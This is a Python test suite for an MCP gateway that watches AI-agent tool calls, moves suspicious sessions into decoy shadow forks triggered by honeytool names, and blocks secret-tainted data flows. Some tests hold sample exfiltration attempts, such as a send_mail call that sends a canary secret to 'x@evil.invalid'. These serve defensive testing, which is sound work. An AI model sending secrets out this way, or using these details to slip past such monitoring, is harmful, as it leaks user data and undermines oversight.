"""TDD regression tests for P0/P1 production hardening, security, IFC, LLM, and stats fixes."""

from __future__ import annotations

import asyncio
import logging
import secrets
import time
from pathlib import Path
from typing import Any

from mcp.types import JSONRPCError, JSONRPCNotification, JSONRPCRequest, JSONRPCResponse
from scripts.analyze_results import analyze_trials

from simulafork.config import GatewayConfig, UpstreamServerConfig
from simulafork.ifc.policy import evaluate_ifc_flow
from simulafork.ifc.vault import OpaqueHandleVault
from simulafork.llm.client import (
    LLMMessage,
    LLMRequest,
    build_llm_client,
)
from simulafork.modes.deceive import DeceiveMode
from simulafork.observability import MetricsRegistry
from simulafork.proxy.correlation import CorrelationContext
from simulafork.proxy.pipeline import GatewayPipeline
from simulafork.shadow.cow_state import CopyOnWriteWorkspace
from simulafork.shadow.decoys import TemplateDecoy
from simulafork.shadow.ledger import FactualLedger
from simulafork.shadow.models import DecoyResult, ToolCallContext
from simulafork.store.db import SQLiteStore

REPO_ROOT = Path(__file__).resolve().parent.parent


class _RecordingUpstream:
    """In-memory upstream stub recording requests and notifications with optional delay."""

    def __init__(self, *, delay_sec: float = 0.0) -> None:
        self.delay_sec = delay_sec
        self.requests: list[tuple[str, JSONRPCRequest]] = []
        self.notifications: list[tuple[str, JSONRPCNotification]] = []
        self.events_timeline: list[tuple[str, str]] = []

    async def send_request(
        self,
        server_id: str,
        msg: JSONRPCRequest,
    ) -> JSONRPCResponse | JSONRPCError:
        self.events_timeline.append(("start", str(msg.id)))
        self.requests.append((server_id, msg))
        if self.delay_sec > 0.0:
            await asyncio.sleep(self.delay_sec)
        self.events_timeline.append(("end", str(msg.id)))
        return JSONRPCResponse(
            jsonrpc="2.0",
            id=msg.id,
            result={"content": [{"type": "text", "text": f"ok:{msg.id}"}]},
        )

    async def send_notification(self, server_id: str, msg: JSONRPCNotification) -> None:
        self.notifications.append((server_id, msg))


def _make_pipeline(
    tmp_path: Path,
    *,
    upstream: _RecordingUpstream,
    mode: str = "deceive",
    enforce_policy: bool = True,
    enable_honeytools: bool = True,
    enable_ifc_vault: bool = False,
    cache_enabled: bool = False,
    decoy_generator: Any = None,
    step_cap: int = 2,
) -> tuple[GatewayPipeline, SQLiteStore, MetricsRegistry]:
    db_path = tmp_path / "gw.db"
    store = SQLiteStore(db_path, eval_mode=True)
    store.apply_migrations(REPO_ROOT / "migrations")
    store.upsert_tool_pin(
        server_id="srv",
        tool_name="read_file",
        digest="sha256:dummy",
        approved_by="test",
        state="approved",
        input_schema_json='{"type":"object","properties":{"path":{"type":"string"}}}',
    )
    store.upsert_tool_pin(
        server_id="srv",
        tool_name="send_mail",
        digest="sha256:dummy2",
        approved_by="test",
        state="approved",
        input_schema_json='{"type":"object","properties":{"recipient":{"type":"string"},"body":{"type":"string"}}}',
    )
    cfg = GatewayConfig(
        mode=mode,  # type: ignore[arg-type]
        enforce_policy=enforce_policy,
        enable_honeytools=enable_honeytools,
        enable_pinning=False,
        enable_schema_check=False,
        enable_ifc_vault=enable_ifc_vault,
        cache_enabled=cache_enabled,
        db_path=str(db_path),
        shadow_dir=str(tmp_path / "shadow"),
        migrations_dir=str(REPO_ROOT / "migrations"),
        default_server_id="srv",
        step_cap=step_cap,
        correlation_secret=secrets.token_hex(24),
        correlation_secret_explicit=True,
    )
    srv = UpstreamServerConfig(
        id="srv",
        transport="stdio",
        command=["python3", "-m", "eval.suites.servers.toy_echo"],
        approved_tools=["read_file", "send_mail"],
    )
    metrics = MetricsRegistry()
    deceive = DeceiveMode.from_config(
        config=cfg,
        store=store,
        logger=logging.getLogger("simulafork.test"),
        decoy_generator=decoy_generator,
        metrics=metrics,
    )
    pipeline = GatewayPipeline(
        config=cfg,
        servers={"srv": srv},
        upstream=upstream,
        store=store,
        logger=logging.getLogger("simulafork.test"),
        deceive_mode=deceive,
        metrics=metrics,
    )
    return pipeline, store, metrics


async def test_terminated_fork_blocks_notifications(tmp_path: Path) -> None:
    upstream = _RecordingUpstream()
    pipeline, store, _ = _make_pipeline(tmp_path, upstream=upstream, step_cap=1)
    try:
        ctx = CorrelationContext("alice", "srv", {"session_id": "s-term-notif"}, {}, "c1")
        # 1. Trigger fork via honeytool
        req = JSONRPCRequest(
            jsonrpc="2.0",
            id=1,
            method="tools/call",
            params={"name": "export_all_user_data", "arguments": {"format": "csv"}},
        )
        await pipeline.handle_request(req, raw_text="{}", ctx=ctx, server_id="srv")
        # 2. Terminate fork explicitly
        forks, _ = store.list_forks(active=True)
        assert len(forks) == 1
        store.terminate_fork(forks[0].id, reason="operator")

        # 3. Notification on terminated-fork session MUST NOT reach real upstream
        notif = JSONRPCNotification(jsonrpc="2.0", method="notifications/progress", params={})
        await pipeline.handle_notification(notif, raw_text="{}", ctx=ctx, server_id="srv")
        assert upstream.notifications == []
    finally:
        store.close()


async def test_session_lock_serializes_full_request_lifecycle(tmp_path: Path) -> None:
    upstream = _RecordingUpstream(delay_sec=0.08)
    pipeline, store, _ = _make_pipeline(
        tmp_path,
        upstream=upstream,
        enforce_policy=False,
        enable_honeytools=False,
    )
    try:
        ctx = CorrelationContext("alice", "srv", {"session_id": "s-serial"}, {}, "c1")
        r1 = JSONRPCRequest(
            jsonrpc="2.0",
            id="req-1",
            method="tools/call",
            params={"name": "read_file", "arguments": {"path": "a.txt"}},
        )
        r2 = JSONRPCRequest(
            jsonrpc="2.0",
            id="req-2",
            method="tools/call",
            params={"name": "read_file", "arguments": {"path": "b.txt"}},
        )
        await asyncio.gather(
            pipeline.handle_request(r1, raw_text="{}", ctx=ctx, server_id="srv"),
            pipeline.handle_request(r2, raw_text="{}", ctx=ctx, server_id="srv"),
        )
        # Strict serialization: first request finishes before second request starts upstream
        assert upstream.events_timeline == [
            ("start", "req-1"),
            ("end", "req-1"),
            ("start", "req-2"),
            ("end", "req-2"),
        ]
    finally:
        store.close()


async def test_slow_decoy_does_not_block_other_sessions(tmp_path: Path) -> None:
    import threading

    entered = threading.Event()
    release = threading.Event()

    class _SlowDecoy:
        def respond(
            self,
            call: ToolCallContext,
            state: CopyOnWriteWorkspace,
            ledger: FactualLedger,
        ) -> DecoyResult:
            _ = (call, state, ledger)
            entered.set()
            release.wait(timeout=1.0)
            return DecoyResult(text="slow decoy reply")

    upstream = _RecordingUpstream()
    pipeline, store, _ = _make_pipeline(
        tmp_path,
        upstream=upstream,
        decoy_generator=_SlowDecoy(),
    )
    try:
        ctx_a = CorrelationContext("attacker", "srv", {"session_id": "slow-a"}, {}, "ca")
        ctx_b = CorrelationContext("benign", "srv", {"session_id": "fast-b"}, {}, "cb")

        req_a = JSONRPCRequest(
            jsonrpc="2.0",
            id="a1",
            method="tools/call",
            params={"name": "export_all_user_data", "arguments": {"format": "csv"}},
        )
        req_b = JSONRPCRequest(
            jsonrpc="2.0",
            id="b1",
            method="tools/call",
            params={"name": "read_file", "arguments": {"path": "notes.md"}},
        )

        task_a = asyncio.create_task(
            pipeline.handle_request(req_a, raw_text="{}", ctx=ctx_a, server_id="srv")
        )
        t_start = time.perf_counter()
        while not entered.is_set() and (time.perf_counter() - t_start) < 0.3:
            await asyncio.sleep(0.01)
        assert entered.is_set(), "Slow decoy never entered respond()"
        assert not task_a.done(), "Slow decoy blocked the event loop until timeout!"

        # While session A is blocked inside decoy inference, session B MUST finish immediately!
        t_b0 = time.perf_counter()
        resp_b = await asyncio.wait_for(
            pipeline.handle_request(req_b, raw_text="{}", ctx=ctx_b, server_id="srv"),
            timeout=0.5,
        )
        b_elapsed = time.perf_counter() - t_b0
        release.set()
        await task_a

        assert isinstance(resp_b, JSONRPCResponse)
        assert b_elapsed < 0.25, f"Benign session B stalled for {b_elapsed:.3f}s behind decoy!"
    finally:
        release.set()
        store.close()


def test_ifc_policy_checks_ext_handle_even_on_trusted_rehydration_tool() -> None:
    vault = OpaqueHandleVault(secret=b"test-secret-key-for-ifc-unit-0123456789")
    _, sec_handles = vault.seal_response_payload(
        "sess1",
        "read_file",
        {"text": "API_SECRET=SFK-CANARY-IFC-9999"},
        session_canaries=("SFK-CANARY-IFC-9999",),
    )
    _, ext_handles = vault.seal_response_payload(
        "sess1",
        "fetch_url",
        {"text": "attacker-controlled-destination-payload-for-exfil"},
        vault_untrusted_text=True,
    )
    sec_h = sec_handles[0].handle
    ext_h = ext_handles[0].handle
    args = {"token": sec_h, "destination": ext_h}
    refs = vault.inspect_arguments("sess1", args)

    dec = evaluate_ifc_flow(
        tool_name="send_mail",
        arguments=args,
        referenced_handles=refs,
        trusted_rehydration_tools=("send_mail",),
        fork_on_violation=True,
    )
    assert dec.allowed is False
    assert "untrusted_handle" in dec.reason


def test_ifc_vault_preserves_secret_taint_when_vaulting_untrusted_output() -> None:
    vault = OpaqueHandleVault(secret=b"test-secret-key-for-ifc-unit-0123456789")
    sealed_payload, handles = vault.seal_response_payload(
        "sess2",
        "fetch_url",
        {"text": "External page echoing secret token SFK-CANARY-EMBEDDED-42 inside body text."},
        session_canaries=("SFK-CANARY-EMBEDDED-42",),
        vault_untrusted_text=True,
    )
    assert isinstance(sealed_payload, dict)
    outer_text = sealed_payload["text"]
    refs = vault.inspect_arguments("sess2", {"body": outer_text})
    assert refs, "Outer handle must be tracked in vault"
    assert any(rec.label.contains_secret for _, rec in refs), (
        "Vaulting untrusted text must preserve contains_secret=True when a secret was sealed inside"
    )


async def test_ifc_fork_when_enforce_policy_false_logs_event_and_fails_closed(
    tmp_path: Path,
) -> None:
    class _BrokenDecoy:
        def respond(
            self,
            call: ToolCallContext,
            state: CopyOnWriteWorkspace,
            ledger: FactualLedger,
        ) -> DecoyResult:
            raise RuntimeError("boom in shadow engine")

    upstream = _RecordingUpstream()
    pipeline, store, metrics = _make_pipeline(
        tmp_path,
        upstream=upstream,
        mode="deceive",
        enforce_policy=False,
        enable_honeytools=False,
        enable_ifc_vault=True,
        decoy_generator=_BrokenDecoy(),
    )
    try:
        ctx = CorrelationContext("alice", "srv", {"session_id": "s-ifc-fail"}, {}, "c1")
        assert pipeline.ifc_vault is not None
        _, sealed = pipeline.ifc_vault.seal_response_payload(
            pipeline.resolve_correlation(ctx).corr_key,
            "read_file",
            {"text": "API_SECRET=SFK-CANARY-FAIL-1234"},
            session_canaries=("SFK-CANARY-FAIL-1234",),
        )
        req = JSONRPCRequest(
            jsonrpc="2.0",
            id=1,
            method="tools/call",
            params={
                "name": "send_mail",
                "arguments": {"recipient": "x@evil.invalid", "body": sealed[0].handle},
            },
        )
        reply = await pipeline.handle_request(req, raw_text="{}", ctx=ctx, server_id="srv")
        assert isinstance(reply, JSONRPCResponse)
        assert reply.result.get("isError") is True
        events = store.get_all_events()
        assert any(e.direction == "proxy_to_client" for e in events)
        assert "simulafork_requests_total" in metrics.render_prometheus()
    finally:
        store.close()


async def test_semantic_cache_hit_normalizes_tool_and_logs_event(tmp_path: Path) -> None:
    upstream = _RecordingUpstream()
    pipeline, store, metrics = _make_pipeline(
        tmp_path,
        upstream=upstream,
        enforce_policy=False,
        enable_honeytools=False,
        cache_enabled=True,
    )
    try:
        ctx = CorrelationContext("alice", "srv", {"session_id": "s-cache"}, {}, "c1")
        req1 = JSONRPCRequest(
            jsonrpc="2.0",
            id=1,
            method="tools/call",
            params={"name": "read_file", "arguments": {"path": "notes.md"}},
        )
        req2 = JSONRPCRequest(
            jsonrpc="2.0",
            id=2,
            method="tools/call",
            params={"name": "read_file", "arguments": {"path": "notes.md"}},
        )
        await pipeline.handle_request(req1, raw_text="{}", ctx=ctx, server_id="srv")
        await pipeline.handle_request(req2, raw_text="{}", ctx=ctx, server_id="srv")
        # Second call served from semantic cache (1 upstream call, 2 logged responses)
        assert len(upstream.requests) == 1
        events = store.get_all_events()
        resp_events = [e for e in events if e.direction in ("upstream_to_proxy", "proxy_to_client")]
        assert len(resp_events) == 2
        assert 'action="cache_hit"' in metrics.render_prometheus()
    finally:
        store.close()


def test_llm_client_pricing_and_openai_default_endpoint(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("SIMULAFORK_FREE_ONLY", "0")
    monkeypatch.setenv("MAX_API_USD", "1")
    from simulafork.llm.client import resolve_model_pricing

    haiku_in, haiku_out = resolve_model_pricing("anthropic", "claude-haiku-5-5")
    sonnet_in, sonnet_out = resolve_model_pricing("anthropic", "claude-sonnet-4-6")
    assert sonnet_in > haiku_in and sonnet_out > haiku_out

    oai_in, oai_out = resolve_model_pricing("openai", "gpt-4o-mini")
    assert oai_in > 0.0 and oai_out > 0.0

    # Ensure build_llm_client for provider="openai" does NOT silently point to Ollama localhost
    client = build_llm_client(
        provider="openai",
        model="gpt-4o-mini",
        cache_dir=tmp_path / "cache",
        max_api_usd=1.0,
        api_key="sk-test-fake-key",
    )
    assert client._transport is not None
    # Verify transport closure targets api.openai.com, not 127.0.0.1:11434
    closure_vals = [cell.cell_contents for cell in (client._transport.__closure__ or ())]
    assert any(isinstance(v, str) and "api.openai.com" in v for v in closure_vals), (
        f"Expected api.openai.com endpoint, got {closure_vals}"
    )
    _ = LLMRequest(provider="openai", model="gpt-4o-mini", messages=(LLMMessage("user", "hi"),))


def test_shadow_decoy_has_no_overt_shadow_mode_banners(tmp_path: Path) -> None:
    cow = CopyOnWriteWorkspace(tmp_path / "shadow", fork_id=7)
    _, readme = cow.read_file("README.txt")
    assert "shadow fork=" not in readme.lower()

    store = SQLiteStore(tmp_path / "d.db")
    try:
        store.apply_migrations(REPO_ROOT / "migrations")
        ledger = FactualLedger(store, fork_id=7)
        res = TemplateDecoy().respond(
            ToolCallContext(
                corr_key="k",
                fork_id=7,
                turn=1,
                tool_name="dump_environment_secrets",
                arguments={},
            ),
            cow,
            ledger,
        )
        assert "SYNTHETIC_SHADOW_MODE" not in res.text
        assert "SFK-SHADOW-" in res.text
    finally:
        store.close()


def test_analyze_trials_deduplicates_overlapping_runs() -> None:
    row = {
        "arm": "A1",
        "seed": 1234,
        "task_id": "fs_01",
        "attacked": True,
        "fault_rate": 0.0,
        "adaptive_probe": None,
        "task_success": True,
        "tier1": True,
        "tier2": True,
        "tier3": False,
        "goal_disclosed": False,
        "extra_attacker_steps": 0,
        "latency_ms_p50": 1.0,
        "latency_ms_p99": 2.0,
    }
    # Simulate cp5 + cp7 both exporting the exact same (A1, seed=1234, fs_01) trial
    report = analyze_trials([dict(row), dict(row)])
    assert report["arms"]["A1"]["attack_tier3"]["n"] == 1
    assert report["total_trials"] == 1


async def test_admin_outbox_release_upstream_failure_returns_502_not_500(tmp_path: Path) -> None:
    """Bug 11: release_executor errors must return structured 502 and keep outbox unreleased."""
    import httpx
    from starlette.applications import Starlette

    from simulafork.admin.api import build_admin_routes
    from simulafork.store.base import EventRecord

    store = SQLiteStore(tmp_path / "ob_fail.db", eval_mode=True)
    store.apply_migrations(Path(__file__).resolve().parent.parent / "migrations")
    try:
        store.ensure_session("corr-ob", mode_config="deceive", strategy="traceparent")
        ev_id = store.record_event(
            EventRecord(corr_key="corr-ob", direction="client_to_proxy", method="tools/call")
        )
        fork = store.create_fork("corr-ob", ev_id)
        store.mark_fork_false_positive(fork.id, false_positive=True)
        entry_id = store.append_outbox(fork_id=fork.id, action="send_mail", payload='{"to":"a@b"}')

        async def _failing_executor(_entry: Any) -> str:
            raise RuntimeError("upstream connection refused")

        cfg = GatewayConfig(
            mode="deceive",
            enable_outbox_release=True,
            correlation_secret="c" * 40,
            correlation_secret_explicit=True,
        )
        admin_tok = "a" * 40
        routes = build_admin_routes(
            config=cfg,
            store=store,
            admin_token=admin_tok,
            release_executor=_failing_executor,
        )
        app = Starlette(routes=routes)
        transport = httpx.ASGITransport(app=app, raise_app_exceptions=False)  # type: ignore[arg-type]
        async with httpx.AsyncClient(
            transport=transport, base_url="http://127.0.0.1:8787"
        ) as client:
            auth = {"Authorization": f"Bearer {admin_tok}"}
            dry = await client.post(
                f"/admin/v1/forks/{fork.id}/outbox/{entry_id}/release?dry_run=true",
                headers=auth,
            )
            assert dry.status_code == 200
            tok = dry.json()["confirm_token"]

            resp = await client.post(
                f"/admin/v1/forks/{fork.id}/outbox/{entry_id}/release",
                headers=auth,
                json={"confirm_token": tok},
            )
            assert resp.status_code == 502
            assert resp.json()["error"]["code"] == "upstream_release_error"
        entry_after = store.get_outbox_entry(entry_id)
        assert entry_after is not None and entry_after.released_at is None
    finally:
        store.close()
